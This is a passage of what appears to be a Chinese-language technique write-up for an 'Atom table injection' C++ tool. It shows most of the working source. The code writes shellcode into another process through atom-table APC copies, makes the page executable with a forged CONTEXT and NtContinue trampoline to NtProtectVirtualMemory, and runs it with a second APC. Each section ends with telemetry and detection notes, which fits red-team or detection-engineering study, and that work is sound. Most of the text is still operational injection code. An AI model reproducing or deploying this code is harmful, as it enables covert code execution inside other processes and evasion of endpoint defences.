    size_t payloadBytes = 0;       // 原始载荷长度
    size_t slabBytes = 0;          // 载荷区对齐后的长度（含末块 NUL 预留 2 字节）
    size_t ctxOff = 0;             // 远端 CONTEXT 偏移
    size_t baseVarOff = 0;         // PVOID BaseAddress 变量偏移（NtProtectVirtualMemory 第 2 参指向值）
    size_t sizeVarOff = 0;         // SIZE_T RegionSize 变量偏移
    size_t oldProtOff = 0;         // ULONG OldProtect 输出槽偏移
    size_t stackSlotOff = 0;       // 伪造栈的 Rsp 偏移（% 16 == 8）
};
// computeLayout：按载荷长度计算各区域偏移；末块 GlobalGetAtomNameW 会补写 2 字节 NUL，故载荷区 +2 后 16 字节对齐。
RemoteLayout computeLayout(size_t payloadBytes) {
    RemoteLayout L;
    L.payloadBytes = payloadBytes;
    L.slabBytes = alignUp16(payloadBytes + 2);      // 为最后一块的终止 NUL 宽字符留出 2 字节
    L.ctxOff = L.slabBytes;
    size_t afterCtx = alignUp16(L.ctxOff + sizeof(CONTEXT));
    L.baseVarOff = afterCtx;
    L.sizeVarOff = L.baseVarOff + 8;
    L.oldProtOff = L.sizeVarOff + 8;
    // 伪造栈：先留 4 字节 oldProt 与 0x40 字节槽位，再对齐并取 +8 使 Rsp%16==8（模拟 call 后入口对齐）
    size_t stackBase = alignUp16(L.oldProtOff + 4 + 0x40);
    L.stackSlotOff = stackBase + 8;
    L.total = alignUp16(L.stackSlotOff + 0x40);
    return L;
}
// openTargetProcess：打开目标进程，主句柄掩码严格保持 PROCESS_VM_OPERATION|PROCESS_VM_WRITE（0x28）。
// 失败分支：拒绝访问 E_PERM(4)；进程不存在 E_NOT_FOUND(1)；其他错误 E_INTERNAL(2)。
HANDLE openTargetProcess(DWORD pid) {
    HANDLE h = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE, FALSE, pid);
    if (h) return h;
    DWORD e = GetLastError();
    if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "OpenProcess denied (VM_OPERATION|VM_WRITE)");
    if (e == ERROR_INVALID_PARAMETER) throw CardError(1, "E_NOT_FOUND", "target process not found");
    throw CardError(2, "E_INTERNAL", "OpenProcess failed: " + std::to_string(e));
}
// openVerifyHandle：额外只读句柄（PROCESS_VM_READ|PROCESS_QUERY_INFORMATION），仅用于回读缓冲与 VirtualQueryEx；
// 失败返回 nullptr，由调用方记 WARN 并跳过回读/页保护确认（可用 --no-verify 显式跳过）。
HANDLE openVerifyHandle(DWORD pid) {
    return OpenProcess(PROCESS_VM_READ | PROCESS_QUERY_INFORMATION, FALSE, pid);
}
// listTargetThreads：用 Toolhelp 线程快照枚举目标 PID 的线程 ID 列表，供选择可告警线程。
// 失败分支：快照创建失败 E_INTERNAL(2)；快照 API 失败时返回空表由调用方报 E_NOT_FOUND。
std::vector<DWORD> listTargetThreads(DWORD pid) {
    std::vector<DWORD> tids;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (snap == INVALID_HANDLE_VALUE) throw CardError(2, "E_INTERNAL", "CreateToolhelp32Snapshot failed");
    THREADENTRY32 te{};
    te.dwSize = sizeof(te);
    if (Thread32First(snap, &te)) {
        do {
            // 只收集属于目标 PID 的线程，System Idle/其他进程线程忽略
            if (te.th32OwnerProcessID == pid) tids.push_back(te.th32ThreadID);
        } while (Thread32Next(snap, &te));
    }
    CloseHandle(snap);
    return tids;
}
// openTargetThread：以 THREAD_SET_CONTEXT|SYNCHRONIZE 打开 APC 目标线程（SYNCHRONIZE 仅用于等待改保护线程退出）。
// 失败分支：拒绝访问 E_PERM(4)；其他错误 E_INTERNAL(2)。
HANDLE openTargetThread(DWORD tid) {
    HANDLE h = OpenThread(THREAD_SET_CONTEXT | SYNCHRONIZE, FALSE, tid);
    if (!h) {
        DWORD e = GetLastError();
        if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "OpenThread denied (THREAD_SET_CONTEXT)");
        throw CardError(2, "E_INTERNAL", "OpenThread failed: " + std::to_string(e));
    }
    return h;
}
// allocRemoteBuffer：在目标进程分配 PAGE_READWRITE 远端缓冲；按清单只拿 RW，后续由 APC 调 NtProtectVirtualMemory 改可执行。
// 失败分支：拒绝访问 E_PERM(4)；其他错误 E_INTERNAL(2)。
PVOID allocRemoteBuffer(HANDLE hProc, size_t total) {
    PVOID p = VirtualAllocEx(hProc, nullptr, total, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!p) {
        DWORD e = GetLastError();
        if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "VirtualAllocEx denied");
        throw CardError(2, "E_INTERNAL", "VirtualAllocEx failed: " + std::to_string(e));
    }
    return p;
}
```

条件：见卡头前提；对目标进程需要 `PROCESS_VM_OPERATION|PROCESS_VM_WRITE`，对目标线程需要 `THREAD_SET_CONTEXT`（加 `SYNCHRONIZE` 以便等待），验证句柄另需 `PROCESS_VM_READ|PROCESS_QUERY_INFORMATION`；目标至少有一个线程，改保护分支还需第二个线程；拒绝访问退出 4、无进程/无线程退出 1。
检测/噪声：`CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD)` 读取全系统线程列表；`OpenProcess` 产生进程句柄打开（掩码 `0x28`，若开验证句柄还会出现 `0x1410` 组合）；`OpenThread(0x00100040)` 打开目标线程；`VirtualAllocEx(PAGE_READWRITE)` 在目标地址空间新增私有可提交 RW 区，为后续 `NtAllocateVirtualMemory`/`VirtualAllocEx` 遥测与内存扫描的可观测点。

### 10. ntdll 导出解析与 APC 队列封装

本段运行时解析 `ntdll.dll` 的 `NtQueueApcThread`、`NtContinue`、`NtProtectVirtualMemory`、`RtlExitUserThread` 导出并校验存在性；`kernel32ApcTarget` 取本进程 `kernel32!GlobalGetAtomNameW` 地址作为第一轮 APC 例程；`queueApcChecked` 封装 `NtQueueApcThread`，按 `NTSTATUS` 判定成功与否（成功记 `apc.*` 日志、失败按短码抛 `CardError`），并在注释中写明 `PKNORMAL_ROUTINE` 三参数与 `rcx/rdx/r8` 的映射。

```cpp
// Atom表注入.cpp 第 10/15 段：ntdll 导出解析与 APC 队列封装
// NtdllApi：运行时解析的 ntdll 导出集合；NtQueueApcThread 参数依次为线程句柄、例程与三个 APC 参数。
struct NtdllApi {
    using PFN_NtQueueApcThread = NTSTATUS (NTAPI*)(HANDLE, PVOID, PVOID, PVOID, PVOID);
    using PFN_NtContinue = NTSTATUS (NTAPI*)(PCONTEXT, BOOLEAN);
    using PFN_NtProtectVirtualMemory = NTSTATUS (NTAPI*)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
    HMODULE mod = nullptr;
    PFN_NtQueueApcThread queueApc = nullptr;
    PFN_NtContinue ntContinue = nullptr;
    PFN_NtProtectVirtualMemory protectVm = nullptr;
    PVOID rtlExitUserThread = nullptr;
};
// resolveNtdll：从已加载 ntdll.dll 解析 APC 相关导出，不链 ntdll.lib。
// 失败分支：ntdll 未加载或任一必需导出缺失抛 E_VERIFY(3)，不继续排队 APC。
NtdllApi resolveNtdll() {
    NtdllApi api;
    api.mod = GetModuleHandleW(L"ntdll.dll");
    if (!api.mod) throw CardError(3, "E_VERIFY", "ntdll.dll not loaded");
    api.queueApc = reinterpret_cast<NtdllApi::PFN_NtQueueApcThread>(GetProcAddress(api.mod, "NtQueueApcThread"));
    api.ntContinue = reinterpret_cast<NtdllApi::PFN_NtContinue>(GetProcAddress(api.mod, "NtContinue"));
    api.protectVm = reinterpret_cast<NtdllApi::PFN_NtProtectVirtualMemory>(
        GetProcAddress(api.mod, "NtProtectVirtualMemory"));
    // RtlExitUserThread 作为远程伪造栈的返回地址，仅取地址不在此处调用
    api.rtlExitUserThread = reinterpret_cast<PVOID>(GetProcAddress(api.mod, "RtlExitUserThread"));
    if (!api.queueApc || !api.ntContinue || !api.protectVm || !api.rtlExitUserThread)
        throw CardError(3, "E_VERIFY", "required ntdll exports not resolved");
    return api;
}
// kernel32ApcTarget：取本进程 kernel32!GlobalGetAtomNameW 地址作为第一轮 APC 例程。
// 同机同会话内系统 DLL 映射基址共享；若目标进程映射到不同基址，该地址在目标内无意义，属版本/环境敏感项。
PVOID kernel32ApcTarget() {
    HMODULE k32 = GetModuleHandleW(L"kernel32.dll");
    if (!k32) throw CardError(3, "E_VERIFY", "kernel32.dll not loaded");
    PVOID p = reinterpret_cast<PVOID>(GetProcAddress(k32, "GlobalGetAtomNameW"));
    if (!p) throw CardError(3, "E_VERIFY", "GlobalGetAtomNameW not exported");
    return p;
}
// queueApcChecked：调用 NtQueueApcThread 把例程排到目标线程；按 NTSTATUS（不是 Win32 LastError）判定。
// 参数位映射：NtQueueApcThread(hThread, Routine, ApcArg1, ApcArg2, ApcArg3) 在目标侧表现为
//   Routine(NormalContext = ApcArg1 -> rcx, SystemArgument1 = ApcArg2 -> rdx, SystemArgument2 = ApcArg3 -> r8)；
//   例程返回值被 APC 派发路径忽略，不按 NTSTATUS 解释。
// 失败分支：STATUS_ACCESS_DENIED(0xC0000022) 归 E_PERM(4)，其他非成功状态归 E_INTERNAL(2)。
void queueApcChecked(const NtdllApi& api, HANDLE hThread, PVOID routine, PVOID a1, PVOID a2, PVOID a3,
                     const char* successEvent, const std::string& detail, long long bytes = -1) {
    if (!hThread) throw CardError(1, "E_ARG", "queueApc: null thread handle");
    if (!routine) throw CardError(1, "E_ARG", "queueApc: null routine");
    NTSTATUS st = api.queueApc(hThread, routine, a1, a2, a3);
    if (st < 0) {
        // 失败状态格式化为十六进制，仅在 err 字段与日志中出现，不含地址
        char hex[24];
        snprintf(hex, sizeof(hex), "0x%08lX", (unsigned long)st);
        bool denied = (st == (NTSTATUS)0xC0000022L);
        const char* sc = denied ? "E_PERM" : "E_INTERNAL";
        int code = denied ? 4 : 2;
        std::string er = std::string(sc) + ": NTSTATUS=" + hex;
        emitLog(kLogError, "apc.fail", code, "NtQueueApcThread failed", er.c_str());
        throw CardError(code, sc, "NtQueueApcThread failed, NTSTATUS=" + std::string(hex));
    }
    // 成功只表示 APC 已进入目标线程 APC 队列，不代表目标线程已进入可告警等待或已执行
    emitLog(kLogInfo, successEvent, 0, detail, nullptr, bytes);
}
```

条件：见卡头前提；`ntdll.dll` 必须已加载且四个导出存在（缺失退出 3）；`NtQueueApcThread` 对目标线程需要 `THREAD_SET_CONTEXT` 权限，`STATUS_ACCESS_DENIED` 退出 4、其他失败状态退出 2；`kernel32!GlobalGetAtomNameW` 与 `ntdll` 导出地址仅在「目标进程与本进程同机同会话共享系统 DLL 基址」前提下有效，需按目标版本实测核对。
检测/噪声：`NtQueueApcThread` 是本卡最核心的内核遥测点（ETW-TI `Microsoft-Windows-Threat-Intelligence` 的 APC 排队事件在支持的版本上可带目标线程、例程地址与三个参数）；本段无独立系统调用，仅解析导出地址与在调用方排队时产生 `apc.*` 事件。

### 11. 第一轮 APC 拷贝、回读验证与原子清理

本段把载荷块原子排到目标线程：`queueChunkCopyApcs` 对每块排队一次 `NtQueueApcThread(hThread, GlobalGetAtomNameW, atom, remoteBuf+offset, chunkChars+1)`，参数位与 `GlobalGetAtomNameW(atom, buf, size)` 一致；`verifyRemotePayload` 用只读验证句柄在 3 秒窗口内轮询远端载荷区是否与原始字节一致（无句柄或 `--no-verify` 时只等待 300 ms 并记 `WARN`）；`deleteChunkAtoms` 在拷贝确认后删除全部块原子，避免测试数据在会话 Atom 表长期驻留。

```cpp
// Atom表注入.cpp 第 11/15 段：第一轮 APC 拷贝、回读验证与原子清理
// queueChunkCopyApcs：为每块原子排队一次 APC，生产例程为 GlobalGetAtomNameW(atom, remoteBuf+offset, chunkChars+1)。
// 参数位映射：NormalContext(rcx)=ATOM、SystemArgument1(rdx)=远端目标地址、SystemArgument2(r8)=size（宽字符数）；
//   GlobalGetAtomNameW 的返回值 UINT 被 APC 派发忽略。
// 失败分支：见 queueApcChecked（权限/状态错误退出 2 或 4）。
void queueChunkCopyApcs(const NtdllApi& api, HANDLE hThread, const RemoteLayout& L,
                        const std::vector<ATOM>& chunkAtoms, const PayloadPlan& plan) {
    PVOID routine = kernel32ApcTarget();
    for (size_t i = 0; i < plan.chunks.size(); ++i) {
        const Chunk& c = plan.chunks[i];
        PVOID dst = reinterpret_cast<BYTE*>(L.base) + c.byteOffset;
        // size 传“块字符数 +1”：GlobalGetAtomNameW 写回 n 个宽字符并在末尾补一个 NUL；
        // 非末块的 NUL 恰好落在下一块起点并被覆盖，末块的 NUL 落在载荷区预留的 +2 字节内。
        size_t sizeChars = c.units.size() + 1;
        std::string detail = "chunk=" + std::to_string(i) + " chars=" + std::to_string(c.units.size()) +
                             " offset=" + std::to_string(c.byteOffset);
        queueApcChecked(api, hThread, routine,
                        reinterpret_cast<PVOID>((ULONG_PTR)chunkAtoms[i]), dst,
                        reinterpret_cast<PVOID>((ULONG_PTR)sizeChars), "apc.copy.queued", detail,
                        (long long)c.units.size() * 2);
    }
}
// verifyRemotePayload：用只读句柄轮询远端载荷区，直到与原始测试载荷逐字节一致或超时。
// 返回 true 表示确认（或显式跳过验证并记 WARN）；返回 false 由调用方按 E_TIMEOUT(2) 退出。
bool verifyRemotePayload(HANDLE hVerify, const RemoteLayout& L, const std::vector<BYTE>& expect) {
    if (!hVerify) {
        // 无只读句柄只能留出调度窗口，无法确认目标线程是否接收 APC
        Sleep(300);
        emitLog(kLogWarn, "apc.copy.unverified", 0,
                "PROCESS_VM_READ handle unavailable; remote payload not verified");
        return true;
    }
    std::vector<BYTE> got(expect.size(), 0);
    const ULONGLONG deadline = GetTickCount64() + kApcVerifyTimeoutMs;
    for (;;) {
        SIZE_T nread = 0;
        BOOL ok = ReadProcessMemory(hVerify, L.base, got.data(), got.size(), &nread);
        // 长度与内容同时一致才判定拷贝完成；ReadProcessMemory 失败（页尚未写入/句柄失效）继续轮询到超时
        if (ok && nread == got.size() && memcmp(got.data(), expect.data(), expect.size()) == 0) {
            emitLog(kLogInfo, "apc.copy.verified", 0, "remote buffer matches shellcode bytes",
                    nullptr, (long long)expect.size());
            return true;
        }
        if (GetTickCount64() >= deadline) break;
        Sleep(50);  // 50 ms 轮询粒度；目标线程须在超时窗口内处于可告警等待
    }
    emitLog(kLogError, "apc.copy.timeout", 2,
            "remote buffer not confirmed; target thread may not be alertable",
            "E_TIMEOUT: APC copy not observed within window");
    return false;
}
// deleteChunkAtoms：拷贝确认后删除全部块原子并清空列表，避免测试数据长期留在会话全局 Atom 表。
void deleteChunkAtoms(std::vector<ATOM>& atoms) {
    for (ATOM a : atoms) deleteAtomSafe(a, "payload chunk");
    size_t n = atoms.size();
    atoms.clear();
    emitLog(kLogInfo, "atom.deleted", 0, "payload atoms deleted: " + std::to_string(n));
}
```

条件：见卡头前提；目标线程必须在排队后进入可告警等待，否则只在 3 秒窗口内轮询并退出 2（`E_TIMEOUT`）；`--no-verify` 或无只读句柄时跳过逐字节确认并记 `WARN`，后续改保护页确认同样跳过；至少一个块、每块 ≤255 宽字符。
检测/噪声：每块产生一条 `NtQueueApcThread` 记录，例程地址指向 `kernel32!GlobalGetAtomNameW`、第一参数为 `0xC000–0xFFFF` 的 ATOM 值、第二参数为目标进程内地址、第三参数为小块整数——这是本卡最具区分度的 APC 遥测特征；若目标线程工作常态是可告警等待（如 `SleepEx`），APC 在等待返回前以 `KiUserApcDispatcher` 帧执行，回读 `ReadProcessMemory` 对目标产生一次只读内存访问。

### 12. RW → RX 保护转换：远程 CONTEXT + NtContinue 调 NtProtectVirtualMemory

本段处理「只拿到 RW 内存」的分支。`writeRemote` 封装 `WriteProcessMemory`；`prepareProtectTrampoline` 在远端数据区写入 `CONTEXT`（`Rip=NtProtectVirtualMemory`、`Rsp` 指向伪造栈、`Rcx=-1`、`Rdx=&base`、`R8=&size`、`R9=PAGE_EXECUTE_READ`）、参数变量与伪造栈（`[Rsp]=RtlExitUserThread`、`[Rsp+0x28]=&OldProtect`）；`makeRemoteExecutable` 排队 APC `NtContinue(&remoteContext)`，等待改保护线程退出（该线程随后 `RtlExitUserThread`），再以 `VirtualQueryEx` 确认目标页含可执行保护位。

```cpp
// Atom表注入.cpp 第 12/15 段：RW→RX 保护转换（远程 CONTEXT + NtContinue + NtProtectVirtualMemory）
// writeRemote：WriteProcessMemory 封装，把本地结构写入远端（主句柄有 PROCESS_VM_WRITE）。
// 失败分支：写入失败或短写抛 E_INTERNAL(2)。
void writeRemote(HANDLE hProc, PVOID remoteAddr, const void* src, size_t len, const char* what) {
    SIZE_T written = 0;
    if (!WriteProcessMemory(hProc, remoteAddr, src, len, &written) || written != len) {
        DWORD e = GetLastError();
        if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", std::string("WriteProcessMemory denied: ") + what);
        throw CardError(2, "E_INTERNAL", std::string("WriteProcessMemory failed: ") + what +
                        " err=" + std::to_string(e));
    }
}
// prepareProtectTrampoline：构造远程 CONTEXT 与参数槽，使 APC 调 ntdll!NtContinue 后直接进入 NtProtectVirtualMemory。
// 5 个参数由寄存器和栈槽传递：rcx=-1（当前进程）、rdx=&baseVar、r8=&sizeVar、r9=PAGE_EXECUTE_READ、
//   [rsp+0x28]=&oldProt；返回地址写 RtlExitUserThread，故该线程改保护后退出，执行 APC 需另排到第二个线程。
void prepareProtectTrampoline(HANDLE hProc, const NtdllApi& api, const RemoteLayout& L, size_t regionBytes) {
    BYTE* rb = reinterpret_cast<BYTE*>(L.base);
    CONTEXT ctx{};
    ctx.ContextFlags = CONTEXT_FULL;
    ctx.Rsp = (DWORD64)(ULONG_PTR)(rb + L.stackSlotOff);
    ctx.Rip = (DWORD64)(ULONG_PTR)api.protectVm;
    ctx.Rcx = (DWORD64)(ULONG_PTR)(HANDLE)(LONG_PTR)-1;  // NtCurrentProcess()
    ctx.Rdx = (DWORD64)(ULONG_PTR)(rb + L.baseVarOff);   // &BaseAddress
    ctx.R8 = (DWORD64)(ULONG_PTR)(rb + L.sizeVarOff);    // &RegionSize
    ctx.R9 = (DWORD64)PAGE_EXECUTE_READ;                 // NewProtect
    ctx.EFlags = 0x202;                                  // 常规 IF 置位、保留位，避免异常标志
    writeRemote(hProc, rb + L.ctxOff, &ctx, sizeof(ctx), "protect CONTEXT");
    // 参数槽：baseVar 存远端缓冲基址（页对齐），sizeVar 存保护字节数，oldProt 初始 0
    PVOID baseVal = L.base;
    SIZE_T sizeVal = regionBytes;
    DWORD oldVal = 0;
    writeRemote(hProc, rb + L.baseVarOff, &baseVal, sizeof(baseVal), "baseVar");
    writeRemote(hProc, rb + L.sizeVarOff, &sizeVal, sizeof(sizeVal), "sizeVar");
    writeRemote(hProc, rb + L.oldProtOff, &oldVal, sizeof(oldVal), "oldProt");
    // 伪造栈：[Rsp]=返回地址 RtlExitUserThread；[Rsp+0x28]=&OldProtect（第 5 个参数的栈传递位）
    PVOID retAddr = api.rtlExitUserThread;
    writeRemote(hProc, rb + L.stackSlotOff, &retAddr, sizeof(retAddr), "return slot");
    PVOID oldProtPtr = rb + L.oldProtOff;
    writeRemote(hProc, rb + L.stackSlotOff + 0x28, &oldProtPtr, sizeof(oldProtPtr), "oldProt slot");
}
// queryRemoteProtect：VirtualQueryEx 查询远端页 Protect；无验证句柄或查询失败返回 false。
bool queryRemoteProtect(HANDLE hVerify, PVOID base, DWORD& protect) {
    if (!hVerify) return false;
    MEMORY_BASIC_INFORMATION mbi{};
    if (VirtualQueryEx(hVerify, base, &mbi, sizeof(mbi)) != sizeof(mbi)) return false;
    protect = mbi.Protect;
    return true;
}
// makeRemoteExecutable：排队 APC(NtContinue, &remoteContext) 触发 NtProtectVirtualMemory，
// 等待改保护线程退出（成功/失败都会在返回后执行 RtlExitUserThread），再用 VirtualQueryEx 确认页可执行。
// 失败分支：APC 排队失败按 queueApcChecked；线程超时未退出 E_TIMEOUT(2)；页仍不可执行 E_VERIFY(3)。
void makeRemoteExecutable(const NtdllApi& api, HANDLE hProc, HANDLE hVerify, HANDLE hProtectThread,
                          const RemoteLayout& L) {
    prepareProtectTrampoline(hProc, api, L, L.total);
    // NtContinue(Context*, TestAlert)：rcx=&remoteContext，rdx=0（不处理挂起 APC）
    queueApcChecked(api, hProtectThread, reinterpret_cast<PVOID>(api.ntContinue),
                    reinterpret_cast<PVOID>(reinterpret_cast<BYTE*>(L.base) + L.ctxOff),
                    nullptr, nullptr, "remote.protect.queued",
                    "APC NtContinue -> NtProtectVirtualMemory(PAGE_EXECUTE_READ)");
    DWORD wr = WaitForSingleObject(hProtectThread, kApcVerifyTimeoutMs);
    if (wr != WAIT_OBJECT_0) {
        emitLog(kLogError, "remote.protect.timeout", 2,
                "protect thread did not exit; APC not consumed", "E_TIMEOUT: protect APC not consumed");
        throw CardError(2, "E_TIMEOUT", "protect APC not consumed within window");
    }
    // 线程已退出只说明 APC 被消费到 RtlExitUserThread；仍需查询页保护确认 NtProtectVirtualMemory 实际生效
    DWORD prot = 0;
    if (queryRemoteProtect(hVerify, L.base, prot)) {
        DWORD exeBits = prot & (PAGE_EXECUTE | PAGE_EXECUTE_READ | PAGE_EXECUTE_READWRITE | PAGE_EXECUTE_WRITECOPY);
        if (!exeBits) {
            char buf[64];
            snprintf(buf, sizeof(buf), "E_VERIFY: protect=0x%lX", (unsigned long)prot);
            emitLog(kLogError, "remote.protect.failed", 3, "remote page is still not executable", buf);
            throw CardError(3, "E_VERIFY", "NtProtectVirtualMemory did not make remote page executable");
        }
        emitLog(kLogInfo, "remote.protect.done", 0, "remote page protection updated", nullptr, (long long)L.total);
    } else {
        emitLog(kLogWarn, "remote.protect.unverified", 0,
                "verify handle unavailable; page protection not confirmed");
    }
}
```

条件：见卡头前提；目标进程至少有两个线程（一个承载拷贝与改保护并在返回后退出，另一个承载执行 APC），否则退出 1（`E_NOT_FOUND`）；远程 `CONTEXT` 与伪造栈假设目标内 `ntdll`/`kernel32` 基址与本进程相同、目标线程可被 APC 唤醒且无 CFG/CET/ACG 拦截，均属版本敏感、未实测项；APC 未被消费退出 2（`E_TIMEOUT`），页仍不可执行退出 3（`E_VERIFY`）。
检测/噪声：`WriteProcessMemory` 向目标远端写入 `CONTEXT` 与参数槽（Sysmon 不带载荷内容的写内存遥测、ETW-TI `NtWriteVirtualMemory` 可见）；APC 例程为 `ntdll!NtContinue` 且第一参数指向远端数据区，随后目标线程以 `RtlExitUserThread` 退出（线程事件与异常线程终止可观测）；`VirtualQueryEx` 查询目标页保护，`Remote address space` 中该页保护由 `RW(0x04)` 变为 `RX(0x20)` 可在扫描快照中看到。

### 13. 第二轮 APC 执行与资源清理管理器

本段完成最后两步：`queueExecuteApc` 排队第二次 `NtQueueApcThread(hExecThread, (PKNORMAL_ROUTINE)remoteBuf, 0, 0, 0)`，把远端缓冲首地址直接当 APC 例程执行（载荷入口收到 `rcx=rdx=r8=0`），并等待 500 ms 观察窗；`CleanupState` 用析构函数统一回收剩余原子、未执行前的远端缓冲与全部句柄，正常完成时置 `remoteLaunched=true` 不再释放远端缓冲（避免释放正在执行的代码页），异常路径则自动删除原子、释放远端页并关闭句柄。

```cpp
// Atom表注入.cpp 第 13/15 段：第二轮 APC 执行与资源清理管理器
// queueExecuteApc：第二次 APC，例程直接设为 remoteBuf，三个参数为 0；排队后短暂等待让目标线程接收执行。
// 失败分支：NtQueueApcThread 失败按 queueApcChecked 抛 E_PERM(4) 或 E_INTERNAL(2)。
void queueExecuteApc(const NtdllApi& api, HANDLE hExecThread, const RemoteLayout& L) {
    // remoteBuf 已在第 12 段改为 PAGE_EXECUTE_READ；APC 例程参数位 rcx/rdx/r8 全部为 0
    queueApcChecked(api, hExecThread, L.base, nullptr, nullptr, nullptr,
                    "apc.execute.queued", "second APC jump to remoteBuf");
    Sleep(kExecSettleMs);  // 留出目标线程进入可告警等待并开始执行的观察时间窗
}
// CleanupState：追踪本程序创建的内核对象与已写入的原子，析构时统一回收，避免异常路径残留。
struct CleanupState {
    HANDLE hProc = nullptr;       // 主进程句柄：PROCESS_VM_OPERATION|PROCESS_VM_WRITE
    HANDLE hVerify = nullptr;     // 只读验证句柄：PROCESS_VM_READ|PROCESS_QUERY_INFORMATION
    HANDLE hThreadCopy = nullptr; // 线程 A：拷贝 APC 与改保护 APC（改保护后退出）
    HANDLE hThreadExec = nullptr; // 线程 B：执行 APC
    PVOID remoteBase = nullptr;   // 远端 PAGE_READWRITE 分配
    size_t remoteTotal = 0;
    bool remoteLaunched = false;  // 已排队执行 APC 后置 true，不再释放远端页
    std::vector<ATOM> atoms;      // 尚未删除的原子（已由第 11 段删除的不会重复加入）
    // 析构自动调用 release；release 不抛异常，可在正常/异常路径重复调用。
    ~CleanupState() { release(); }
    // release：删除剩余原子、在未执行时释放远端缓冲、关闭全部句柄。
    void release() {
        for (ATOM a : atoms) {
            ATOM r = GlobalDeleteAtom(a);  // 按引用计数删除本程序写入的原子
            (void)r;                        // 析构路径不抛也不记日志，避免掩盖原始异常
        }
        atoms.clear();
        // 先保持主句柄有效以便 VirtualFreeEx 释放；仅在执行 APC 尚未排队时释放远端页
        if (remoteBase && hProc && !remoteLaunched) {
            VirtualFreeEx(hProc, remoteBase, 0, MEM_RELEASE);
            remoteBase = nullptr;
        }
        auto closeOne = [](HANDLE& h) {
            if (h) { CloseHandle(h); h = nullptr; }
        };
        closeOne(hThreadExec);
        closeOne(hThreadCopy);
        closeOne(hVerify);
        closeOne(hProc);
    }
};
```

条件：见卡头前提；执行 APC 须在改保护成功之后排队到未被改保护线程占用的第二个目标线程，`remoteBuf` 页面此时应为可执行；`remoteLaunched=true` 后析构不再释放远端页，残留页由可弃目标进程退出或被测试者结束进程回收；中途失败时析构删除原子并用 `VirtualFreeEx(MEM_RELEASE)` 释放远端页。
检测/噪声：第二次 `NtQueueApcThread` 的例程参数是目标进程内无映像文件的私有地址（`remoteBuf`），排队后目标线程出现从匿名可执行页取指的 `KiUserApcDispatcher` 调用栈；`CleanupState` 在失败路径产生 `NtFreeVirtualMemory`/`VirtualFreeEx` 与 `GlobalDeleteAtom` 调用，属可观测清理行为。

### 14. 自检、枚举模式与 run 编排

本段串联全流程：`runSelftest` 只校验载荷分块与探针长度并输出摘要（不打开进程、不写 Atom、不排 APC）；`runEnumerate` 只读列出当前会话 Atom 表区间内的字符串原子数量与 ATOM/长度；`run` 解析参数、合并配置、读取载荷，按模式路由，正式路径依次完成探针原子、远端分配、块原子写入、第一轮拷贝 APC 与回读、删除原子、改保护、第二轮执行 APC，并在异常路径依赖 `CleanupState` 回收。匿名命名空间在本段末尾闭合。

```cpp
// Atom表注入.cpp 第 14/15 段：自检、枚举模式与 run 编排
// runSelftest：只读自检；校验载荷分块、探针长度与块上限，不打开进程、不写 Atom 表、不排 APC。
// 失败分支：<ATOM_DATA> 非 1..255 宽字符抛 E_ARG(1)。
void runSelftest(const Options& o, const PayloadPlan& plan) {
    emitLog(kLogInfo, "selftest.begin", 0, "read-only payload and atom constraint check");
    std::wstring probe = toWide(o.atomData);
    if (probe.empty() || probe.size() > kMaxAtomChars)
        throw CardError(1, "E_ARG", "atom_data must be 1..255 wide chars");
    emitLog(kLogInfo, "selftest.ok", 0, "chunk plan valid; no atom or process write performed");
    std::printf("selftest ok: bytes=%zu chunks=%zu chunk_chars=%lu atom_data_chars=%zu no_write=1\n",
                plan.raw.size(), plan.chunks.size(), (unsigned long)o.chunkChars, probe.size());
}
// runEnumerate：读取当前会话 Atom 表 0xC000–0xFFFF 区间的字符串原子数量、ATOM 值与名称长度，不打印内容。
// 失败分支：GlobalGetAtomTable 导出缺失只记 WARN 并返回空表；kernel32 不可用抛 E_INTERNAL(2)。
void runEnumerate() {
    emitLog(kLogInfo, "atom.enumerate.begin", 0, "enumerating session atom table range 0xC000-0xFFFF");
    std::vector<AtomInfo> list = enumerateStringAtoms();
    emitLog(kLogInfo, "atom.enumerate.ok", 0, "string atoms counted in range: " + std::to_string(list.size()));
    std::printf("atom enumerate: string_atoms=%zu range=0xC000-0xFFFF\n", list.size());
    size_t shown = list.size() < 64 ? list.size() : 64;  // 防止其他程序原子过多时刷屏
    for (size_t i = 0; i < shown; ++i)
        std::printf("  atom=0x%04X chars=%u\n", (unsigned)list[i].atom, list[i].chars);
}
// run：主流程编排；返回进程退出码 0，任何失败以 CardError 抛出由 main 写 fatal 并映射退出码 1–4。
int run(int argc, char** argv) {
    Options o = parseArgs(argc, argv);
    if (o.help) {
        // --help 不加载配置、不打开日志文件，只打印用法
        std::printf("usage: Atom表注入.exe [--config <path>] [--log-level LEVEL] [--log-file PATH]\n"
                    "  [--target-pid N] [--target-tid N] [--shellcode-file PATH] [--chunk-chars N]\n"
                    "  [--atom-data STR] [--selftest] [--enumerate] [--no-verify] [--help]\n");
        return 0;
    }
    loadConfig(o);                       // 四层合并 + 校验 + 打开日志文件
    PayloadPlan plan = readAndPlan(o);   // 读取并校验载荷宽字符约束
    if (o.selftest) { runSelftest(o, plan); return 0; }
    if (o.enumerateAtoms) { runEnumerate(); return 0; }
    // 正式路径：CleanupState 在栈上持有全部资源，任何异常自动回收
    CleanupState st;
    // 主句柄只申请清单规定的 VM_OPERATION|VM_WRITE；验证句柄单独申请并允许失败降级
    st.hProc = openTargetProcess(o.targetPid);
    if (!o.noVerify) {
        st.hVerify = openVerifyHandle(o.targetPid);
        if (!st.hVerify)
            emitLog(kLogWarn, "verify.unavailable", 0, "PROCESS_VM_READ handle denied; readback checks skipped");
    }
    // 选择两个目标线程：A 承载拷贝与改保护（返回后退出），B 承载执行 APC；仅一个线程时拒绝
    std::vector<DWORD> tids = listTargetThreads(o.targetPid);
    if (tids.empty()) throw CardError(1, "E_NOT_FOUND", "target process has no thread to deliver APC");
    DWORD copyTid = o.targetTid != 0 ? o.targetTid : tids[0];
    DWORD execTid = 0;
    for (DWORD t : tids) {
        if (t != copyTid) { execTid = t; break; }
    }
